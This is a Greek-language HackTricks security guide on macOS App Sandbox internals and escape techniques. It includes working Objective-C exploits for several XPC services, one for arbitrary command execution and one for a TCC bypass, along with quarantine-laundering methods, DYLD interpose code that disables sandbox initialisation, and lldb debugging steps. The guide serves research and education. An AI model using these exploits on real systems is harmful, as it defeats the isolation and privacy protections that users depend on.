# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>Εντοπισμός σφαλμάτων και παράκαμψη του Sandbox του macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Διαδικασία φόρτωσης του Sandbox

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Εικόνα από <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Στην προηγούμενη εικόνα μπορούμε να δούμε **πώς φορτώνεται το sandbox** όταν εκτελείται μια εφαρμογή με το δικαίωμα **`com.apple.security.app-sandbox`** .

Ο μεταγλωττιστής θα συνδέσει το `/usr/lib/libSystem.B.dylib` με το δυαδικό αρχείο.

Στη συνέχεια, η **`libSystem.B`** καλεί διάφορες συναρτήσεις, μέχρι η **`xpc_pipe_routine`** να στείλει τα δικαιώματα της εφαρμογής στην **`securityd`**. Η securityd ελέγχει αν η διεργασία πρέπει να περιοριστεί μέσα στο sandbox και, αν ναι, την περιορίζει.\
Τέλος, το sandbox ενεργοποιείται με μια κλήση στο **`__sandbox_ms`**, το οποίο καλεί το **`__mac_syscall`**.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Πιθανές παρακάμψεις

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Παράκαμψη του χαρακτηριστικού καραντίνας

Στα **αρχεία που δημιουργούνται από διεργασίες εντός sandbox** προστίθεται το **χαρακτηριστικό καραντίνας** για την αποτροπή διαφυγών από το sandbox: αν αποθέσετε μια νέα εφαρμογή και προσπαθήσετε να την εκκινήσετε, η σημαία καραντίνας θα την εμποδίσει. Επομένως, **αν μπορείτε να αποθέσετε ένα αρχείο ή έναν φάκελο *χωρίς* το χαρακτηριστικό καραντίνας, μπορείτε να διαφύγετε από το App Sandbox** — απλώς αποθέστε ένα πακέτο `.app` και εκκινήστε το με το `open`, καθώς η νέα διεργασία εκτελείται μέσω του LaunchServices και όχι μέσα στο δικό σας sandbox.

Ο αξιόπιστος τρόπος για να αποθέσετε κάτι **χωρίς καραντίνα** είναι να ζητήσετε από **μια άλλη διεργασία να δημιουργήσει το αρχείο για εσάς**. Όπως τεκμηριώνει ο Mickey Jin στο [**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), το **App Sandbox** επισημαίνει τα αποθέσιμα αρχεία με το χαρακτηριστικό καραντίνας, αλλά οι **υπηρεσίες XPC που εκτελούνται στο Service Sandbox δεν το κάνουν**. Επομένως, αρκετές υπηρεσίες XPC χωρίς έλεγχο ταυτότητας θα μπορούσαν να χρησιμοποιηθούν ως μηχανισμός «ξεπλύματος καραντίνας»:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) και **CVE-2023-32414** (`ArchiveService`): εξάγουν ένα αρχείο που τους δίνει μια εφαρμογή εντός sandbox σε επιλεγμένη τοποθεσία **χωρίς να μεταφέρουν το χαρακτηριστικό xattr καραντίνας** στο περιεχόμενο που εξάγεται.
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): η διέλευση καταλόγων στο `submitSignpostDataWithConfig:` επέτρεπε τη δημιουργία **αυθαίρετων καταλόγων χωρίς καραντίνα**, κάτι που αρκεί για να δημιουργηθεί ολόκληρη η δομή ενός πακέτου `.app` έξω από το κοντέινερ.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): προσαρτά έναν δίσκο DMG σε καραντίνα **χωρίς να θέτει σε καραντίνα τη συσκευή που προκύπτει**, οπότε είναι δυνατή η εκκίνηση των εφαρμογών στον προσαρτημένο τόμο.

> [!TIP]
> Η εξαγωγή συνήθως **αφαιρεί το δικαίωμα εκτέλεσης**. Η λύση που χρησιμοποιήθηκε στο CVE-2023-27944 ήταν να τοποθετηθεί ένας **συμβολικός σύνδεσμος** προς ένα υπάρχον υπογεγραμμένο δυαδικό αρχείο συστήματος (π.χ. το `/System/Library/CoreServices/Automator Application Stub`) ως το κύριο εκτελέσιμο του πακέτου, ώστε να μπορεί να εκκινηθεί χωρίς να χρειάζεται το `+x` σε αρχείο που αποτέθηκε.

> [!CAUTION]
> Ο λόγος που λειτουργεί αυτό είναι ότι ο έλεγχος βασίζεται στη **σημαία του στοιχείου που εκκινείται**: *«Όταν εκτελείται μια εφαρμογή ή άλλος εκτελέσιμος κώδικας από το Finder ή το γραφικό περιβάλλον, το macOS ελέγχει τη σημαία καραντίνας του πριν από τη φόρτωσή του»*, και μόνο τότε *«παραδίδεται στο Gatekeeper για τους πλήρεις ελέγχους ασφαλείας της “πρώτης εκτέλεσης”»* ([Επεξήγηση: Καραντίνα](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Αν δεν υπάρχει σημαία στο πακέτο που εκκινείτε, δεν γίνεται έλεγχος από το Gatekeeper — και αυτός ακριβώς είναι ο μηχανισμός που παρέχουν τα παραπάνω CVE.<sup>[[5]](#references)</sup>
>
> Σημειώστε ότι αν ένα πακέτο `.app` έχει ήδη εξουσιοδοτηθεί για εκτέλεση (έχει ένα xattr καραντίνας με ενεργοποιημένη τη σημαία «εξουσιοδοτημένο για εκτέλεση»), θα μπορούσατε επίσης να το εκμεταλλευτείτε... με τη διαφορά ότι πλέον δεν μπορείτε να γράψετε μέσα σε πακέτα **`.app`** , εκτός αν έχετε κάποια προνομιούχα δικαιώματα TCC (που δεν θα έχετε μέσα σε sandbox).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Κατάχρηση της λειτουργίας Open

Στα [**προηγούμενα παραδείγματα παράκαμψης του sandbox του Word**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv) φαίνεται πώς θα μπορούσε να γίνει κατάχρηση της λειτουργίας **`open`** του CLI για την παράκαμψη του sandbox.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Πράκτορες/Δαίμονες εκκίνησης

Ακόμα κι αν μια εφαρμογή **προορίζεται να εκτελείται σε sandbox** (`com.apple.security.app-sandbox`), είναι δυνατό να παρακαμφθεί το sandbox αν η εφαρμογή **εκκινηθεί από ένα LaunchAgent** (`~/Library/LaunchAgents`), για παράδειγμα.\
Όπως εξηγείται σε [**αυτήν την ανάρτηση**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818), αν θέλετε να εξασφαλίσετε μονιμότητα με μια εφαρμογή που εκτελείται σε sandbox, μπορείτε να την κάνετε να εκτελείται αυτόματα ως LaunchAgent και ίσως να εισαγάγετε κακόβουλο κώδικα μέσω μεταβλητών περιβάλλοντος DyLib.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Κατάχρηση τοποθεσιών αυτόματης εκκίνησης

Αν μια διεργασία σε sandbox μπορεί να **εγγράψει** σε μια τοποθεσία από την οποία **πρόκειται αργότερα να εκτελεστεί το δυαδικό αρχείο από μια εφαρμογή εκτός sandbox**, θα μπορεί να **διαφύγει απλώς τοποθετώντας** εκεί το δυαδικό αρχείο. Χαρακτηριστικά παραδείγματα τέτοιων τοποθεσιών είναι οι `~/Library/LaunchAgents` ή `/System/Library/LaunchDaemons`.

Γι' αυτό μπορεί να χρειαστείτε ακόμη και **2 βήματα**: να εκτελέσετε τον κώδικά σας μέσω μιας διεργασίας με **λιγότερο περιοριστικό sandbox** (`file-read*`, `file-write*`), ο οποίος θα εγγράψει σε μια τοποθεσία από την οποία θα **εκτελεστεί εκτός sandbox**.

Δείτε αυτήν τη σελίδα σχετικά με τις **τοποθεσίες αυτόματης εκκίνησης**:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Κατάχρηση άλλων διεργασιών

Αν από τη διεργασία σε sandbox μπορείτε να **παραβιάσετε άλλες διεργασίες** που εκτελούνται σε λιγότερο περιοριστικά sandbox (ή χωρίς sandbox), θα μπορείτε να διαφύγετε στο δικό τους sandbox:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Διαθέσιμες υπηρεσίες Mach συστήματος και χρήστη

Το sandbox επιτρέπει επίσης την επικοινωνία με ορισμένες **υπηρεσίες Mach** μέσω XPC, όπως ορίζονται στο προφίλ `application.sb`. Αν μπορείτε να **κάνετε κατάχρηση** μιας από αυτές τις υπηρεσίες, ίσως μπορέσετε να **διαφύγετε από το sandbox**.

Όπως αναφέρεται σε [αυτήν την ανάλυση](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/), οι πληροφορίες σχετικά με τις υπηρεσίες Mach αποθηκεύονται στο `/System/Library/xpc/launchd.plist`. Μπορείτε να βρείτε όλες τις υπηρεσίες Mach συστήματος και χρήστη αναζητώντας μέσα σε αυτό το αρχείο τα `<string>System</string>` και `<string>User</string>`.<sup>[[4]](#references)</sup>

Επιπλέον, μπορείτε να ελέγξετε αν μια υπηρεσία Mach είναι διαθέσιμη σε μια εφαρμογή που εκτελείται σε sandbox, καλώντας το `bootstrap_look_up`:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Διαθέσιμες υπηρεσίες Mach PID

Αυτές οι υπηρεσίες Mach χρησιμοποιήθηκαν αρχικά για [διαφυγή από το sandbox σε αυτήν την ανάλυση](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/). Τότε, **όλες οι υπηρεσίες XPC που απαιτούνταν** από μια εφαρμογή και το πλαίσιο εργασίας της ήταν ορατές στον τομέα PID της εφαρμογής (πρόκειται για υπηρεσίες Mach με `ServiceType` ως `Application`).<sup>[[4]](#references)</sup>

Για να **επικοινωνήσετε με μια υπηρεσία XPC τομέα PID**, αρκεί να την καταχωρίσετε μέσα στην εφαρμογή με μια γραμμή όπως η εξής:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Επιπλέον, μπορείτε να βρείτε όλες τις υπηρεσίες Mach **Application** αναζητώντας στο `System/Library/xpc/launchd.plist` το `<string>Application</string>`.

Ένας άλλος τρόπος για να βρείτε έγκυρες υπηρεσίες XPC είναι να ελέγξετε όσες βρίσκονται στο:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Μπορείτε να βρείτε αρκετά παραδείγματα κατάχρησης αυτής της τεχνικής στην [**αρχική ανάλυση**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)· παρακάτω, ωστόσο, παρατίθενται μερικά συνοπτικά παραδείγματα.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Αυτή η υπηρεσία επιτρέπει κάθε σύνδεση XPC επιστρέφοντας πάντα `YES`, ενώ η μέθοδος `runTask:arguments:withReply:` εκτελεί μια αυθαίρετη εντολή με αυθαίρετες παραμέτρους.

Το exploit ήταν «τόσο απλό όσο»:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Αυτή η υπηρεσία XPC επέτρεπε τη σύνδεση κάθε πελάτη επιστρέφοντας πάντα `YES`, ενώ η μέθοδος `createZipAtPath:hourThreshold:withReply:` δεχόταν τη διαδρομή ενός φακέλου και τον συμπίεζε σε αρχείο ZIP.

Επομένως, είναι δυνατό να δημιουργηθεί μια πλαστή δομή φακέλων εφαρμογής, να συμπιεστεί και έπειτα να αποσυμπιεστεί και να εκτελεστεί, ώστε να παρακαμφθεί το sandbox, καθώς τα νέα αρχεία δεν θα έχουν το χαρακτηριστικό καραντίνας.

Το exploit ήταν:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Αυτή η υπηρεσία XPC επιτρέπει την παροχή πρόσβασης ανάγνωσης και εγγραφής σε μια αυθαίρετη διεύθυνση URL στον πελάτη XPC μέσω της μεθόδου `extendAccessToURL:completion:`, η οποία δεχόταν οποιαδήποτε σύνδεση. Καθώς η υπηρεσία XPC διαθέτει FDA, είναι δυνατό να γίνει κατάχρηση αυτών των δικαιωμάτων ώστε να παρακαμφθεί πλήρως το TCC.

Το exploit ήταν:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Στατική μεταγλώττιση και δυναμική σύνδεση

[**Αυτή η έρευνα**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/) ανακάλυψε δύο τρόπους παράκαμψης του sandbox. Επειδή το sandbox εφαρμόζεται από τον χώρο χρήστη κατά τη φόρτωση της βιβλιοθήκης **libSystem** , αν ένα εκτελέσιμο αρχείο μπορούσε να αποφύγει τη φόρτωσή της, δεν θα περιοριζόταν ποτέ από το sandbox:<sup>[[2]](#references)</sup>

- Αν το εκτελέσιμο αρχείο είχε **μεταγλωττιστεί εξ ολοκλήρου στατικά**, θα μπορούσε να αποφύγει τη φόρτωση αυτής της βιβλιοθήκης.
- Αν το **εκτελέσιμο αρχείο δεν χρειαζόταν να φορτώσει καμία βιβλιοθήκη** (επειδή ο συνδέτης βρίσκεται επίσης στο libSystem), δεν θα χρειαζόταν να φορτώσει το libSystem.

### <span class="translation-source-anchor" id="shellcodes"></span>Κώδικες κελύφους

Σημειώστε ότι **ακόμη και τα shellcode** σε ARM64 πρέπει να συνδεθούν με το `libSystem.dylib`:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Περιορισμοί που δεν κληρονομούνται

Όπως εξηγείται στο **[μπόνους αυτής της ανάλυσης](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** , ένας περιορισμός sandbox όπως ο εξής:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

μπορεί να παρακαμφθεί με την εκτέλεση, για παράδειγμα, μιας νέας διεργασίας:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Ωστόσο, φυσικά, αυτή η νέα διεργασία δεν θα κληρονομήσει δικαιώματα ή προνόμια από τη γονική διεργασία.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Αντικατάσταση ενός κληρονομημένου sandbox με χαρακτηριστικά εκκίνησης διεργασίας (παλαιότερες εκδόσεις του macOS)

Μια κανονική θυγατρική διεργασία `posix_spawn()` κληρονομεί το sandbox της γονικής διεργασίας. Σε εκδόσεις του macOS πριν από τη διόρθωση του Φεβρουαρίου 2026, μια διεργασία με sandbox μπορούσε, αντί γι’ αυτό, να περάσει ένα **ενσωματωμένο όνομα προφίλ** στην πολιτική MAC του `Sandbox` μέσω της `posix_spawnattr_setmacpolicyinfo_np()`. Στη συνέχεια, η θυγατρική διεργασία λάμβανε αυτό το προφίλ *αντί για* τους περιορισμούς της γονικής διεργασίας. Το ενσωματωμένο προφίλ `no-network` εξακολουθούσε να επιτρέπει την πρόσβαση στον αρχικό κατάλογο του χρήστη, οπότε μια θυγατρική διεργασία, όπως η `/bin/bash`, μπορούσε να ενεργεί σε αρχεία στα οποία δεν είχε πρόσβαση η γονική διεργασία του App Sandbox. Αυτό διαφέρει από τη διαδρομή [`open` του LaunchServices](#not-inherited-restrictions), όπου μια ξεχωριστή υπηρεσία εκκινεί τη διεργασία. Για τη γενική διαδρομή εισόδου, δείτε τα [χαρακτηριστικά εκκίνησης διεργασίας ειδικά για την πολιτική MAC](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input).<sup>[[7]](#references)</sup>

Για να δοκιμάσετε το όριο σε έναν **επηρεασμένο, απομονωμένο κεντρικό υπολογιστή macOS**, δημιουργήστε ένα ακίνδυνο αρχείο-canary στον αρχικό κατάλογο, έξω από το κοντέινερ της εφαρμογής. Εκτελέστε πρώτα την ίδια θυγατρική διεργασία από έναν ήδη περιορισμένο με sandbox γονέα, αρχικά με τη συνηθισμένη `posix_spawn()` και έπειτα με ένα blob χαρακτηριστικών εκκίνησης Sandbox που επιλέγει `no-network`· συγκρίνετε αν η θυγατρική διεργασία μπορεί να διαβάσει το αρχείο-canary. Το παρακάτω απόσπασμα χρησιμοποιεί τον ιδιωτικό ορισμό του `sandbox_spawnattr_t` και τις δηλώσεις συναρτήσεων από τον [δειγματικό εκκινητή](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) του Siguza. Κατά την ενσωμάτωσή του σε μια εφαρμογή δοκιμής, προσθέστε τον συνηθισμένο χειρισμό σφαλμάτων.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

Η επιτυχής επιστροφή της `posix_spawn()` δεν αποδεικνύει διαφυγή: ελέγξτε **την πραγματική πρόσβαση της θυγατρικής διεργασίας στα αρχεία** σε σύγκριση με τη συνηθισμένη βασική συμπεριφορά της θυγατρικής διεργασίας. Τα συστήματα με διορθώσεις απορρίπτουν ένα ενσωματωμένο προφίλ που ζητά ένας ήδη περιορισμένος με sandbox καλών, εκτός αν διαθέτει το ιδιωτικό δικαίωμα `com.apple.private.security.sandbox-spawnattrs`. Μην εκλαμβάνετε αυτήν την ιστορική συμπεριφορά ως τρέχοντα τρόπο παράκαμψης.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Δικαιώματα

Σημειώστε ότι ορισμένες **ενέργειες** μπορεί να **επιτρέπονται από το sandbox** αν μια εφαρμογή διαθέτει συγκεκριμένο **δικαίωμα**, όπως στο εξής:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Παράκαμψη μέσω interposing

Για περισσότερες πληροφορίες σχετικά με το **interposing** , δείτε:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interpose το `_libsecinit_initializer` για να αποτρέψετε το sandbox

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interpose το `__mac_syscall` για να αποτρέψετε το Sandbox

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>Εντοπισμός σφαλμάτων και παράκαμψη του Sandbox με lldb

Ας μεταγλωττίσουμε μια εφαρμογή που θα πρέπει να περιορίζεται από sandbox:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Έπειτα μεταγλωττίστε την εφαρμογή:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Η εφαρμογή θα προσπαθήσει να **διαβάσει** το αρχείο **`~/Desktop/del.txt`**, κάτι που το **Sandbox δεν θα επιτρέψει**.\
> Δημιουργήστε εκεί ένα αρχείο, καθώς μόλις παρακαμφθεί το Sandbox, θα μπορεί να το διαβάσει:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Ας εντοπίσουμε σφάλματα στην εφαρμογή για να δούμε πότε φορτώνεται το Sandbox:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 